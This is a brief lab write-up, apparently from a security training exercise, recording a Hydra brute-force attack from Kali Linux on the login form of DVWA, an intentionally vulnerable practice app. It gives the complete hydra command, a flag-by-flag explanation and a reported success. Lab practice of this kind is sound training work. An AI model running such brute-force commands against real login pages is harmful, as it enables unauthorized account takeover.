# Attack Simulation

## Attack Tool: Hydra
Attacker Machine: Kali Linux
Target: DVWA

---

## Command Used

hydra -l admin -p password 192.168.223.145 -s 8080 http-get-form "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect"

---

## Attack Explanation

-l admin → Target username  
-p password → Password attempt  
-s 8080 → Target port  
http-get-form → Web form attack  

---

## Result

Hydra successfully identified valid credentials.

Attack type: Web brute force attack  
Target: DVWA login page  
Status: Successful